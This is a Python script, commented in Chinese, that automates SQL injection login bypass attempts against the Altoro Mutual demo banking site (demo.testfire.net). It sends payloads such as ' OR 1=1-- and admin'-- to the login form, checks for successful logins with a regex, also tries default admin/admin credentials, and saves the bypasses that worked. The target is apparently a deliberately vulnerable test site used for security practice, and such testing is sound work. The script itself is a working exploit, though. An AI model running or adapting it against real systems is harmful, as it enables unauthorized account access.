"""SQLi 判据修正：testfire 的 doLogin 吞错误 -> 用"登录是否成功"判定。

登录成功的信号（任一）：
  - 302 到 /index.jsp 或 /bank/main.jsp
  - body 含 "Welcome" / "Sign Off" / "ACCOUNT" / "Altoro Mutual"
  - 出现 admin 相关字样
"""
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
BASE = Path(__file__).resolve().parent / "jobs" / "t14-real" / "base"
T = "http://demo.testfire.net"
HDR = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                     "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
       "Content-Type": "application/x-www-form-urlencoded"}

SUCCESS = re.compile(r"(Sign Off|Welcome|ACCOUNT|Hello Admin|Sign off|"
                     r"bank/main\.jsp|logout\.jsp)", re.I)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return super().redirect_request(req, fp, code, msg, headers, newurl)


def load(name):
    import importlib.util
    spec = importlib.util.spec_from_file_location(f"m_{name}", BASE / f"{name}.py")
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def post(path, form):
    r = urllib.request.Request(T + path, data=urllib.parse.urlencode(form).encode(),
                               headers=HDR, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, resp.geturl(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("location", ""), e.read().decode("utf-8", "replace")


def main():
    pay = load("payloads")
    cands = pay.sqli() + ["' OR 1=1--", "admin'--", "' OR '1'='1'--", "1' OR '1'='1"]

    print("== 基线（正确密码 vs 错误密码）")
    for uid, pw, tag in (("admin", "admin", "admin/admin"), ("jdoe", "x", "jdoe/wrong")):
        st, url, body = post("/doLogin", {"uid": uid, "passw": pw, "btnSubmit": "Login"})
        hit = bool(SUCCESS.search(url + body))
        print(f"  {tag:14} {st} url={url[:60]:60} login_ok={hit}")

    print("\n== SQLi 候选")
    wins = []
    for p in dict.fromkeys(cands):
        for pw in ("x", ""):
            st, url, body = post("/doLogin", {"uid": p, "passw": pw, "btnSubmit": "Login"})
            hit = bool(SUCCESS.search(url + body))
            print(f"  uid={p!r:24} pw={pw!r:5} {st} login_ok={hit!s:5} "
                  f"{url[:48]}")
            if hit:
                wins.append({"uid": p, "passw": pw, "status": st, "url": url})
            time.sleep(0.5)

    print(f"\n== SQLi 登录绕过成功 {len(wins)} 个")
    for w in wins:
        print("   ", w)
    out = Path(__file__).resolve().parent / "sqli_result.json"
    out.write_text(json.dumps(wins, ensure_ascii=False, indent=1), encoding="utf-8")
    print("->", out)
    return 0 if wins else 1


if __name__ == "__main__":
    sys.exit(main())
